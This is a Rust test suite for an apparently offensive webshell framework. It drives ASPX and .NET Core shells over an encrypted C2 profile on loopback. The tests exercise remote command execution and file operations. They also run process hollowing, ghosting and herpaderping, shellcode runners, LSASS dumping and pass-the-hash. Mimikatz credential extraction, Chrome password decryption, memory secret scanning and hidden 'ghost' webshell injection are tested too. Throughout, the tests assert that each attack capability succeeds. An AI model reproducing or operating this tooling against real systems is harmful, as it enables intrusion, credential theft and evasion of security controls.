//! Live loopback test for the C# ASPX payload + DotnetWsDriver.
//! Requires local AspNetHost.exe serving a generated shell.aspx on 127.0.0.1:18661.
//! Run with: cargo test -p ws-runtime --test dotnet_live -- --ignored --nocapture

use std::sync::Arc;

use serde_json::{json, Value};
use ws_core::encoding::b64_decode;
use ws_core::model::{RuntimeKind, ShellAuth, ShellProfile};
use ws_traffic::{C2Profile, ProfileCodec, TrafficCodec};
use ws_transport::{HttpClientConfig, ProfileChannel, RequestChannel};

use ws_runtime::{DotnetWsDriver, Operation, OperationResult, RuntimeDriver, ShellClient};

const PROFILE_YAML: &str = r#"name: default_json
supportPayload:
  - java
  - dotnet
requestEncryptionChain: "xor->gzip->base64->json"
responseDecryptionChain: "xor->gzip->base64->json"
request:
  requestMethod: POST
  requestHeaders:
    Content-Type: application/json
  requestBody: "@@@CHANNEL"
response:
  responseCode: 200
  responseBody: "@@@CHANNEL"
"#;

fn profile(url: &str, runtime: RuntimeKind) -> ShellProfile {
    ShellProfile {
        id: "dotnet-live".into(),
        url: url.into(),
        runtime,
        payload: "wsnext".into(),
        cryption: "xor".into(),
        auth: ShellAuth {
            password: "wsnext-bind-key!".into(),
            secret_key: "689d8c242be5f6f0".into(),
            runtime_key: String::new(),
        },
        timeouts: ws_core::model::Timeouts {
            connect_ms: 5000,
            read_ms: 30000,
        },
        ..Default::default()
    }
}

#[tokio::test]
#[ignore = "requires local AspNetHost serving generated shell.aspx on 127.0.0.1:18661"]
async fn dotnet_aspx_live_loopback() {
    let url =
        std::env::var("WSNET_URL").unwrap_or_else(|_| "http://127.0.0.1:18661/shell.aspx".into());
    let runtime = if url.to_ascii_lowercase().ends_with(".asmx") {
        RuntimeKind::Aspx
    } else {
        RuntimeKind::NetFramework
    };
    let mut profile = profile(&url, runtime);
    let yaml = match std::env::var("WSNET_PROFILE") {
        Ok(path) => std::fs::read_to_string(&path).expect("read profile yaml"),
        Err(_) => PROFILE_YAML.to_string(),
    };
    let c2 = Arc::new(C2Profile::parse("live", &yaml).unwrap());
    let codec: Arc<dyn TrafficCodec> = Arc::new(ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&profile);
    let headers = profile.default_request_headers();
    let channel = Arc::new(
        ProfileChannel::new_with_bind_key(
            c2,
            profile.url.clone(),
            cfg,
            headers,
            &profile.auth.password,
        )
        .unwrap(),
    ) as Arc<dyn RequestChannel>;
    profile.req_left.clear();
    profile.req_right.clear();
    let client = ShellClient::new(profile, codec, channel);
    let driver = DotnetWsDriver::new();

    let info = driver
        .execute(&client, Operation::Info)
        .await
        .expect("info");
    println!("INFO: {info:?}");
    assert!(matches!(info, OperationResult::Basic(_)));

    let cmd = driver
        .execute(
            &client,
            Operation::Cmd {
                command: "echo dotnet-live-ok".into(),
            },
        )
        .await
        .expect("cmd");
    println!("CMD: {cmd:?}");
    match cmd {
        OperationResult::Cmd { stdout, exit_code } => {
            assert!(stdout.contains("dotnet-live-ok"), "stdout={stdout:?}");
            assert_eq!(exit_code, 0);
        }
        other => panic!("unexpected cmd: {other:?}"),
    }

    let list = driver
        .execute(
            &client,
            Operation::FileList {
                path: "C:\\Windows".into(),
            },
        )
        .await
        .expect("list");
    match &list {
        OperationResult::Files(entries) => {
            println!("FILES: {} entries", entries.len());
            assert!(entries.len() > 10);
            assert!(entries
                .iter()
                .any(|e| e.name.eq_ignore_ascii_case("System32")));
        }
        other => panic!("unexpected list: {other:?}"),
    }

    let tmp = "C:\\Users\\nox\\AppData\\Local\\Temp\\wsnext_dotnet_live.txt";
    let data = ws_core::encoding::b64_encode(b"dotnet-file-ok");
    driver
        .execute(
            &client,
            Operation::FileWrite {
                path: tmp.into(),
                data_b64: data.clone(),
            },
        )
        .await
        .expect("write");
    let read = driver
        .execute(&client, Operation::FileRead { path: tmp.into() })
        .await
        .expect("read");
    match read {
        OperationResult::FileData { data_b64 } => {
            assert_eq!(b64_decode(&data_b64).unwrap(), b"dotnet-file-ok");
        }
        other => panic!("unexpected read: {other:?}"),
    }
    driver
        .execute(&client, Operation::FileDelete { path: tmp.into() })
        .await
        .expect("delete");

    let params_json = json!({"method": "list", "args": {}}).to_string();
    let procs = driver
        .execute(
            &client,
            Operation::ModuleInvoke {
                module: "taskmanager".into(),
                params_json,
            },
        )
        .await
        .expect("module");
    match procs {
        OperationResult::Json { json } => {
            let v: Value = serde_json::from_str(&json).unwrap();
            assert!(
                v.get("processes")
                    .and_then(|p| p.as_array())
                    .map(|a| !a.is_empty())
                    .unwrap_or(false),
                "v={v}"
            );
        }
        other => panic!("unexpected module result: {other:?}"),
    }
}

#[tokio::test]
#[ignore = "requires local AspNetHost serving generated shell.aspx on 127.0.0.1:18661"]
async fn dotnet_process_inject_live_loopback() {
    let url =
        std::env::var("WSNET_URL").unwrap_or_else(|_| "http://127.0.0.1:18661/shell.aspx".into());
    let mut profile = profile(&url, RuntimeKind::NetFramework);
    let yaml = match std::env::var("WSNET_PROFILE") {
        Ok(path) => std::fs::read_to_string(&path).expect("read profile yaml"),
        Err(_) => PROFILE_YAML.to_string(),
    };
    let c2 = Arc::new(C2Profile::parse("live", &yaml).unwrap());
    let codec: Arc<dyn TrafficCodec> = Arc::new(ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&profile);
    let headers = profile.default_request_headers();
    let channel = Arc::new(
        ProfileChannel::new_with_bind_key(
            c2,
            profile.url.clone(),
            cfg,
            headers,
            &profile.auth.password,
        )
        .unwrap(),
    ) as Arc<dyn RequestChannel>;
    profile.req_left.clear();
    profile.req_right.clear();
    let client = ShellClient::new(profile, codec, channel);
    let driver = DotnetWsDriver::new();

    let invoke = |module: &str, method: &str, args: Value| {
        let params = json!({"method": method, "args": args}).to_string();
        let client = &client;
        let driver = &driver;
        let module = module.to_string();
        async move {
            let res = driver
                .execute(
                    client,
                    Operation::ModuleInvoke {
                        module,
                        params_json: params,
                    },
                )
                .await
                .expect("module invoke");
            match res {
                OperationResult::Json { json } => serde_json::from_str::<Value>(&json).unwrap(),
                other => panic!("unexpected result: {other:?}"),
            }
        }
    };

    let info = invoke("process_inject", "info", json!({})).await;
    println!("PI INFO: {info}");
    assert_eq!(info["success"], true);

    let pe_path =
        std::env::var("WSNET_TEST_PE").unwrap_or_else(|_| r"C:\Windows\System32\whoami.exe".into());
    let pe = std::fs::read(&pe_path).expect("read test PE");
    let pe_b64 = ws_core::encoding::b64_encode(&pe);

    for (module, method, fake) in [
        ("process_ghosting", "", r"C:\Windows\System32\whoami.exe"),
        (
            "process_herpaderping",
            "",
            r"C:\Windows\System32\whoami.exe",
        ),
        ("process_hollowing", "", r"C:\Windows\System32\notepad.exe"),
    ] {
        let args = json!({
            "data": pe_b64,
            "fakePath": fake,
            "startupArgs": "/user",
            "wait": true,
            "captureOutput": true,
            "timeout": 15000,
        });
        let r = invoke(module, method, args).await;
        println!("PI {module}: {r}");
        assert_eq!(r["success"], true, "{module} failed: {r}");
        let out = r["output"].as_str().unwrap_or("");
        assert!(!out.trim().is_empty(), "{module} produced no output: {r}");
        if let Some(staged) = r["stagedFile"].as_str() {
            let _ = std::fs::remove_file(staged);
        }
    }

    // Client-side PE -> shellcode conversion (stub64/stub32) fed into scrunner.
    let (converted, log) = ws_core::pe_to_shellcode::convert_pe(&pe, &[]).expect("pe_to_shellcode");
    println!("PE2SC size={} log={log:?}", converted.len());
    assert_eq!(&converted[..4], b"MZER");
    let r = invoke(
        "process_inject",
        "scrunner",
        json!({
            "data": ws_core::encoding::b64_encode(&converted),
            "fakePath": r"C:\Windows\System32\notepad.exe",
            "wait": true,
            "captureOutput": true,
            "timeout": 15000,
        }),
    )
    .await;
    println!("PI scrunner(converted): {r}");
    assert_eq!(r["success"], true, "scrunner failed: {r}");
    assert!(
        !r["output"].as_str().unwrap_or("").trim().is_empty(),
        "scrunner produced no output: {r}"
    );

    for method in ["create_thread", "callback", "section"] {
        let r = invoke(
            "inline_scrunner",
            "",
            json!({"data": ws_core::encoding::b64_encode(&[0x31, 0xc0, 0xc3]), "method": method}),
        )
        .await;
        println!("PI inline {method}: {r}");
        assert_eq!(r["success"], true, "{method} failed: {r}");
    }
}

#[tokio::test]
#[ignore = "requires local AspNetHost serving generated shell.aspx on 127.0.0.1:18661"]
async fn dotnet_presets_live_loopback() {
    let url =
        std::env::var("WSNET_URL").unwrap_or_else(|_| "http://127.0.0.1:18661/shell.aspx".into());
    let mut profile = profile(&url, RuntimeKind::NetFramework);
    let yaml = match std::env::var("WSNET_PROFILE") {
        Ok(path) => std::fs::read_to_string(&path).expect("read profile yaml"),
        Err(_) => PROFILE_YAML.to_string(),
    };
    let c2 = Arc::new(C2Profile::parse("live", &yaml).unwrap());
    let codec: Arc<dyn TrafficCodec> = Arc::new(ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&profile);
    let headers = profile.default_request_headers();
    let channel = Arc::new(
        ProfileChannel::new_with_bind_key(
            c2,
            profile.url.clone(),
            cfg,
            headers,
            &profile.auth.password,
        )
        .unwrap(),
    ) as Arc<dyn RequestChannel>;
    profile.req_left.clear();
    profile.req_right.clear();
    let client = ShellClient::new(profile, codec, channel);
    let driver = DotnetWsDriver::new();

    let call = |module: &str, method: &str, args: Value| {
        let params = json!({"method": method, "args": args}).to_string();
        let client = &client;
        let driver = &driver;
        let module = module.to_string();
        async move {
            let res = driver
                .execute(
                    client,
                    Operation::ModuleInvoke {
                        module,
                        params_json: params,
                    },
                )
                .await
                .expect("module invoke");
            match res {
                OperationResult::Json { json } => serde_json::from_str::<Value>(&json).unwrap(),
                other => panic!("unexpected result: {other:?}"),
            }
        }
    };

    let info = call("presets", "info", json!({})).await;
    println!("PRESETS INFO: {info}");
    assert_eq!(info["success"], true);

    let rdp = call("presets", "rdp_query", json!({})).await;
    println!("RDP QUERY: {rdp}");
    assert_eq!(rdp["success"], true);
    assert!(rdp["portNumber"].as_u64().unwrap_or(0) > 0, "rdp={rdp}");

    let dump_path = std::env::temp_dir().join("wsnext_seclogon_test.dmp");
    let _ = std::fs::remove_file(&dump_path);
    let mut any_dump_ok = false;
    for tech in ["direct", "duplicate", "seclogon"] {
        let _ = std::fs::remove_file(&dump_path);
        let dump = call(
            "presets",
            "lsass_dump",
            json!({ "technique": tech, "path": dump_path.to_string_lossy() }),
        )
        .await;
        println!("LSASS DUMP {tech}: {dump}");
        assert_eq!(dump["module"], "presets");
        if dump["success"] == true {
            let dump_size = dump_path.metadata().map(|m| m.len()).unwrap_or(0);
            assert!(dump_size > 0x1000, "dump too small: {dump_size}");
            any_dump_ok = true;
        } else {
            assert!(!dump["error"].as_str().unwrap_or("").is_empty(), "{dump}");
        }
        let _ = std::fs::remove_file(&dump_path);
    }
    let auto = call(
        "presets",
        "lsass_dump",
        json!({ "technique": "auto", "path": dump_path.to_string_lossy() }),
    )
    .await;
    println!("LSASS DUMP auto: {auto}");
    assert!(
        auto["success"] == true || !auto["error"].as_str().unwrap_or("").is_empty(),
        "{auto}"
    );
    if auto["success"] == true {
        any_dump_ok = true;
    }
    let _ = std::fs::remove_file(&dump_path);
    println!("LSASS dump any_ok={any_dump_ok}");

    let bad = call("presets", "add_user_admin", json!({})).await;
    println!("ADD USER (missing args): {bad}");
    assert_eq!(bad["success"], false);
    assert!(bad["error"].as_str().unwrap_or("").contains("username"));
}

#[tokio::test]
#[ignore = "requires local AspNetHost serving generated shell.aspx on 127.0.0.1:18661"]
async fn dotnet_hash_helpers_live_loopback() {
    let url =
        std::env::var("WSNET_URL").unwrap_or_else(|_| "http://127.0.0.1:18661/shell.aspx".into());
    let mut profile = profile(&url, RuntimeKind::NetFramework);
    let yaml = match std::env::var("WSNET_PROFILE") {
        Ok(path) => std::fs::read_to_string(&path).expect("read profile yaml"),
        Err(_) => PROFILE_YAML.to_string(),
    };
    let c2 = Arc::new(C2Profile::parse("live", &yaml).unwrap());
    let codec: Arc<dyn TrafficCodec> = Arc::new(ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&profile);
    let headers = profile.default_request_headers();
    let channel = Arc::new(
        ProfileChannel::new_with_bind_key(
            c2,
            profile.url.clone(),
            cfg,
            headers,
            &profile.auth.password,
        )
        .unwrap(),
    ) as Arc<dyn RequestChannel>;
    profile.req_left.clear();
    profile.req_right.clear();
    let client = ShellClient::new(profile, codec, channel);
    let driver = DotnetWsDriver::new();

    let call = |module: &str, method: &str, args: Value| {
        let params = json!({"method": method, "args": args}).to_string();
        let client = &client;
        let driver = &driver;
        let module = module.to_string();
        async move {
            let res = driver
                .execute(
                    client,
                    Operation::ModuleInvoke {
                        module,
                        params_json: params,
                    },
                )
                .await
                .expect("module invoke");
            match res {
                OperationResult::Json { json } => serde_json::from_str::<Value>(&json).unwrap(),
                other => panic!("unexpected result: {other:?}"),
            }
        }
    };

    // MD4(NT hash) self-check: NTLM("password") = 8846f7eaee8fb117ad06bdd830b7586c
    let h = call("presets", "ntlm_hash", json!({"password": "password"})).await;
    println!("NTLM_HASH: {h}");
    assert_eq!(h["ntlm"], "8846f7eaee8fb117ad06bdd830b7586c");

    // invalid PTH hash rejected without touching LSASS
    let bad = call(
        "presets",
        "login_as",
        json!({"username": "Administrator", "ntlm": "zzzz"}),
    )
    .await;
    println!("LOGIN_AS bad hash: {bad}");
    assert_eq!(bad["success"], false);
    assert!(bad["error"].as_str().unwrap_or("").contains("invalid NTLM"));
    // valid hash format for a non-existent user: fails cleanly at LogonUserW(NEW_CREDENTIALS)
    let no_user = call(
        "presets",
        "login_as",
        json!({"username": "wsnext_no_such_user_zz", "ntlm": "8846f7eaee8fb117ad06bdd830b7586c"}),
    )
    .await;
    println!("LOGIN_AS nonexistent user: {no_user}");
    assert_eq!(no_user["success"], false);
    let perr = no_user["error"].as_str().unwrap_or("");
    assert!(
        perr.contains("LogonUserW")
            || perr.contains("OpenProcess(lsass")
            || perr.contains("PTH failed"),
        "err={no_user}"
    );

    // Dedicated mimikatz module: probe + structured logonpasswords parser + run via WsMimikatz.exe
    let probe = call("mimikatz", "probe", json!({})).await;
    println!("MIMIKATZ probe: {probe}");
    assert_eq!(probe["success"], true);

    let sample = concat!(
        "Authentication Id : 0 ; 123456 (00000000:0001e240)\r\n",
        "User Name         : Administrator\r\n",
        "Domain            : CONTOSO\r\n",
        "\tmsv :\r\n",
        "\t [00000003] Primary\r\n",
        "\t * Username : Administrator\r\n",
        "\t * Domain   : CONTOSO\r\n",
        "\t * NTLM     : 8846f7eaee8fb117ad06bdd830b7586c\r\n",
        "\t * SHA1     : cbe31d1e4b2f0e8a6f0d6a2e6f9c5e5f6a7b8c9d\r\n",
        "\twdigest :\r\n",
        "\t * Username : bob\r\n",
        "\t * Domain   : CONTOSO\r\n",
        "\t * Password : P@ssw0rd!\r\n",
    );
    let parsed = call("mimikatz", "parse", json!({ "text": sample })).await;
    println!("MIMIKATZ parse: {parsed}");
    assert_eq!(parsed["success"], true);
    assert_eq!(parsed["hashCount"], 1);
    assert_eq!(parsed["hashes"][0]["userName"], "Administrator");
    assert_eq!(
        parsed["hashes"][0]["ntlm"],
        "8846f7eaee8fb117ad06bdd830b7586c"
    );
    assert_eq!(parsed["credentialCount"], 2);

    let ws_mimi = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../assets/payloads/postex/WsMimikatz.exe");
    let bytes = std::fs::read(&ws_mimi).expect("read WsMimikatz.exe");
    let run = call(
        "mimikatz",
        "run",
        json!({
            "mimikatzBase64": ws_core::encoding::b64_encode(&bytes),
            "command": "\"standard::whoami\"",
            "readWaitTime": 30000,
        }),
    )
    .await;
    println!("MIMIKATZ run: {}", run["output"]);
    assert_eq!(run["success"], true, "{run}");
    assert!(
        !run["output"].as_str().unwrap_or("").trim().is_empty(),
        "empty mimikatz output: {run}"
    );
    assert!(run.get("credentials").is_some());
    assert!(run.get("hashes").is_some());
}

#[tokio::test]
#[ignore = "requires local AspNetHost serving generated shell.aspx on 127.0.0.1:18661"]
async fn dotnet_csharp_fix_verify_live() {
    let url =
        std::env::var("WSNET_URL").unwrap_or_else(|_| "http://127.0.0.1:18661/shell.aspx".into());
    let mut profile = profile(&url, RuntimeKind::NetFramework);
    let yaml = match std::env::var("WSNET_PROFILE") {
        Ok(path) => std::fs::read_to_string(&path).expect("read profile yaml"),
        Err(_) => PROFILE_YAML.to_string(),
    };
    let c2 = Arc::new(C2Profile::parse("live", &yaml).unwrap());
    let codec: Arc<dyn TrafficCodec> = Arc::new(ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&profile);
    let headers = profile.default_request_headers();
    let channel = Arc::new(
        ProfileChannel::new_with_bind_key(
            c2,
            profile.url.clone(),
            cfg,
            headers,
            &profile.auth.password,
        )
        .unwrap(),
    ) as Arc<dyn RequestChannel>;
    profile.req_left.clear();
    profile.req_right.clear();
    let client = ShellClient::new(profile, codec, channel);
    let driver = DotnetWsDriver::new();

    let call = |module: &str, method: &str, args: Value| {
        let params = json!({"method": method, "args": args}).to_string();
        let client = &client;
        let driver = &driver;
        let module = module.to_string();
        async move {
            let res = driver
                .execute(
                    client,
                    Operation::ModuleInvoke {
                        module,
                        params_json: params,
                    },
                )
                .await
                .expect("module invoke");
            match res {
                OperationResult::Json { json } => serde_json::from_str::<Value>(&json).unwrap(),
                other => panic!("unexpected result: {other:?}"),
            }
        }
    };

    // 1) tokenmanager prepare must fail fast without SeImpersonatePrivilege
    let t0 = std::time::Instant::now();
    let prep = call("tokenmanager", "prepare", json!({})).await;
    let prep_ms = t0.elapsed().as_millis();
    println!("PREPARE ({prep_ms}ms): {prep}");
    assert_eq!(prep["success"], false);
    assert_eq!(prep["code"], "MISSING_SEIMPERSONATE");
    assert!(prep_ms < 5000, "prepare should fail fast, took {prep_ms}ms");

    // 2) memoryspider must find canary env secret
    let t0 = std::time::Instant::now();
    let spider = call("memoryspider", "scan", json!({"scope": "all"})).await;
    let spider_ms = t0.elapsed().as_millis();
    println!(
        "MEMORYSPIDER ({spider_ms}ms): success={} total={} scannedBytes={} scannedRegions={} categories={}",
        spider["success"],
        spider["totalFound"],
        spider["scannedBytes"],
        spider["scannedRegions"],
        spider["categories"]
            .as_array()
            .map(|a| a
                .iter()
                .filter_map(|c| c["name"].as_str().map(|s| s.to_string()))
                .collect::<Vec<_>>()
                .join(","))
            .unwrap_or_default()
    );
    assert_eq!(spider["success"], true);
    assert!(spider["scannedRegions"].as_u64().unwrap_or(0) > 0);
    let spider_text = serde_json::to_string(&spider).unwrap();
    assert!(
        spider_text.contains("DB_PASSWORD") || spider_text.contains("Sup3rSecretLocal!"),
        "memoryspider missed canary env: {spider_text}"
    );
    if let Some(cats) = spider["categories"].as_array() {
        for c in cats {
            let items = c["items"].as_array().cloned().unwrap_or_default();
            let sample: Vec<String> = items
                .iter()
                .take(4)
                .map(|it| format!("{} = {}", it["key"], it["value"]))
                .collect();
            println!(
                "  [{}] {} items: {}",
                c["name"],
                items.len(),
                sample.join(" | ")
            );
        }
    }
    assert!(
        spider["categories"]
            .as_array()
            .unwrap()
            .iter()
            .any(|c| c["name"] == "ProcessMemory"),
        "missing ProcessMemory category"
    );

    // 3) mimikatz logonpasswords must fail fast and not report bogus success
    let ws_mimi = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../assets/payloads/postex/WsMimikatz.exe");
    let mimi_bytes = std::fs::read(&ws_mimi).expect("read WsMimikatz.exe");
    let t0 = std::time::Instant::now();
    let mimi = call(
        "mimikatz",
        "logonpasswords",
        json!({
            "mimikatzBase64": ws_core::encoding::b64_encode(&mimi_bytes),
            "readWaitTime": 15000,
        }),
    )
    .await;
    let mimi_ms = t0.elapsed().as_millis();
    println!(
        "MIMIKATZ logonpasswords ({mimi_ms}ms): success={} err={} out={}",
        mimi["success"], mimi["error"], mimi["output"]
    );
    assert_eq!(mimi["success"], false);
    assert!(
        mimi_ms < 12000,
        "mimikatz should fail fast, took {mimi_ms}ms"
    );
    assert!(!mimi["error"].as_str().unwrap_or("").is_empty());

    // 4) sharpweb Chromium decryptor must read saved Chrome logins without SharpWeb bug
    let sw_dll = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../assets/payloads/postex/SharpWeb.dll");
    let sw_host = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../assets/runtime/csharp/out/WsSharpWeb.exe");
    let sw = call(
        "sharpweb",
        "run",
        json!({
            "browser": "all",
            "sharpwebBase64": ws_core::encoding::b64_encode(&std::fs::read(&sw_dll).unwrap()),
            "hostBase64": ws_core::encoding::b64_encode(&std::fs::read(&sw_host).unwrap()),
        }),
    )
    .await;
    let sw_out = sw["output"].as_str().unwrap_or("");
    println!(
        "SHARPWEB: success={} chromium={} firefox={} total={} outHead={}",
        sw["success"],
        sw["chromiumCredentialCount"],
        sw["firefoxCredentialCount"],
        sw["credentialCount"],
        sw_out.chars().take(1200).collect::<String>()
    );
    assert_eq!(sw["success"], true);
    assert!(
        !sw_out.contains("参数错误"),
        "old SharpWeb bug still present"
    );
    assert!(
        sw["chromiumCredentialCount"].as_u64().unwrap_or(0) > 0,
        "expected decrypted Chromium credentials: {sw_out}"
    );
    assert!(
        sw_out.contains("Chromium credential") || sw_out.contains("Chromium Credential"),
        "no chromium credential lines: {sw_out}"
    );

    // 5) tokenmanager info exposes spooler tool; screen capture, avscan, ghostwebshell work
    let tinfo = call("tokenmanager", "info", json!({})).await;
    println!("TOKENMANAGER info: {tinfo}");
    assert!(tinfo["tools"]
        .as_array()
        .unwrap()
        .iter()
        .any(|v| v == "spooler"));

    let scr = call("screen", "capture", json!({})).await;
    println!(
        "SCREEN capture: success={} width={} height={} size={} b64len={}",
        scr["success"],
        scr["width"],
        scr["height"],
        scr["size"],
        scr["imageBase64"].as_str().map(|s| s.len()).unwrap_or(0)
    );
    assert_eq!(scr["success"], true, "{scr}");
    assert!(scr["imageBase64"].as_str().unwrap_or("").len() > 100);

    let av = call("avscan", "scan", json!({})).await;
    println!(
        "AVSCAN: success={} processesScanned={} detected={}",
        av["success"], av["processesScanned"], av["count"]
    );
    assert_eq!(av["success"], true, "{av}");

    let gh = call(
        "ghostwebshell",
        "inject",
        json!({"virtualPath": "/ghost_ui_test.aspx", "contents": "GHOST-UI-OK"}),
    )
    .await;
    println!("GHOST inject: {gh}");
    assert_eq!(gh["success"], true, "{gh}");
    let ghl = call("ghostwebshell", "list", json!({})).await;
    println!("GHOST list: {ghl}");
    assert!(ghl["shells"]
        .as_array()
        .unwrap()
        .iter()
        .any(|s| s["virtualPath"] == "/ghost_ui_test.aspx"));
    let ghr = call(
        "ghostwebshell",
        "remove",
        json!({"virtualPath": "/ghost_ui_test.aspx"}),
    )
    .await;
    println!("GHOST remove: {ghr}");
    assert_eq!(ghr["success"], true, "{ghr}");

    // 6) C# database module contract + provider diagnostics
    let dbinfo = call("database", "info", json!({})).await;
    println!("DB INFO: {dbinfo}");
    assert_eq!(dbinfo["success"], true);
    let drv = call("database", "drivers", json!({})).await;
    println!("DB DRIVERS: {drv}");
    assert_eq!(drv["success"], true);
    let h2 = call(
        "database",
        "test",
        json!({"connection": {"driver": "h2", "host": "127.0.0.1", "port": 0, "database": "x"}}),
    )
    .await;
    println!("DB h2: {h2}");
    assert_eq!(h2["success"], false);
    assert!(h2["error"].as_str().unwrap_or("").contains("Java-only"));
    let my = call(
        "database",
        "test",
        json!({"connection": {"driver": "mysql", "host": "127.0.0.1", "port": 3306, "database": "x", "username": "root", "password": ""}}),
    )
    .await;
    println!("DB mysql(no driver): {my}");
    assert_eq!(my["success"], false);
    assert!(
        my["error"]
            .as_str()
            .unwrap_or("")
            .contains("provider not available")
            || my["error"].as_str().unwrap_or("").contains("driver"),
        "unexpected mysql error: {my}"
    );
    let ms = call(
        "database",
        "test",
        json!({"connection": {"driver": "mssql", "host": "127.0.0.1", "port": 1433, "database": "master", "username": "sa", "password": "x"}}),
    )
    .await;
    println!("DB mssql(builtin provider, no server): {ms}");
    assert_eq!(ms["success"], false);
    assert!(
        !ms["error"]
            .as_str()
            .unwrap_or("")
            .contains("provider not available"),
        "builtin SqlClient provider should be found: {ms}"
    );
}

#[tokio::test]
#[ignore = "requires local .NET Core Kestrel host serving generated .cshtml on 127.0.0.1:18670"]
async fn netcore_cshtml_live_loopback() {
    let url = std::env::var("WSNET_NETCORE_URL")
        .unwrap_or_else(|_| "http://127.0.0.1:18670/shell.cshtml".into());
    let mut profile = profile(&url, RuntimeKind::NetCore);
    let yaml = match std::env::var("WSNET_PROFILE") {
        Ok(path) => std::fs::read_to_string(&path).expect("read profile yaml"),
        Err(_) => PROFILE_YAML.to_string(),
    };
    let c2 = Arc::new(C2Profile::parse("live-netcore", &yaml).unwrap());
    let codec: Arc<dyn TrafficCodec> = Arc::new(ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&profile);
    let headers = profile.default_request_headers();
    let channel = Arc::new(
        ProfileChannel::new_with_bind_key(
            c2,
            profile.url.clone(),
            cfg,
            headers,
            &profile.auth.password,
        )
        .unwrap(),
    ) as Arc<dyn RequestChannel>;
    profile.req_left.clear();
    profile.req_right.clear();
    let client = ShellClient::new(profile, codec, channel);
    let driver = DotnetWsDriver::netcore();

    let info = driver
        .execute(&client, Operation::Info)
        .await
        .expect("info");
    println!("NETCORE INFO: {info:?}");
    assert!(matches!(info, OperationResult::Basic(_)));

    let cmd = driver
        .execute(
            &client,
            Operation::Cmd {
                command: "echo netcore-live-ok".into(),
            },
        )
        .await
        .expect("cmd");
    println!("NETCORE CMD: {cmd:?}");
    match cmd {
        OperationResult::Cmd { stdout, exit_code } => {
            assert!(stdout.contains("netcore-live-ok"), "stdout={stdout:?}");
            assert_eq!(exit_code, 0);
        }
        other => panic!("unexpected cmd: {other:?}"),
    }

    let list = driver
        .execute(&client, Operation::FileList { path: ".".into() })
        .await
        .expect("list");
    match &list {
        OperationResult::Files(entries) => {
            println!("NETCORE FILES: {} entries", entries.len());
            assert!(!entries.is_empty());
        }
        other => panic!("unexpected list: {other:?}"),
    }

    let procs = driver
        .execute(
            &client,
            Operation::ModuleInvoke {
                module: "taskmanager".into(),
                params_json: json!({"method": "list", "args": {}}).to_string(),
            },
        )
        .await
        .expect("module");
    match procs {
        OperationResult::Json { json } => {
            let v: Value = serde_json::from_str(&json).unwrap();
            assert!(
                v.get("processes")
                    .and_then(|p| p.as_array())
                    .map(|a| !a.is_empty())
                    .unwrap_or(false),
                "v={v}"
            );
        }
        other => panic!("unexpected module result: {other:?}"),
    }

    // Extended .NET Core post-ex modules (relay_common + module on demand).
    for (module, method, needle) in [
        ("policyprobe", "info", "policyprobe"),
        ("mimikatz", "info", "mimikatz"),
        ("presets", "info", "presets"),
        ("tokenmanager", "list", "success"),
        ("bof", "info", "bof"),
        ("shellcode", "info", "shellcode"),
        ("reflective_dll", "info", "reflective"),
        ("process_inject", "info", "process"),
        ("sharpweb", "info", "sharpweb"),
    ] {
        let res = driver
            .execute(
                &client,
                Operation::ModuleInvoke {
                    module: module.into(),
                    params_json: json!({"method": method, "args": {}}).to_string(),
                },
            )
            .await
            .unwrap_or_else(|e| panic!("{module}.{method}: {e}"));
        match res {
            OperationResult::Json { json } => {
                println!("NETCORE MODULE {module}: {}", &json[..json.len().min(180)]);
                assert!(
                    json.to_ascii_lowercase().contains(needle),
                    "{module} unexpected result: {json}"
                );
            }
            other => panic!("{module}: unexpected result: {other:?}"),
        }
    }
}
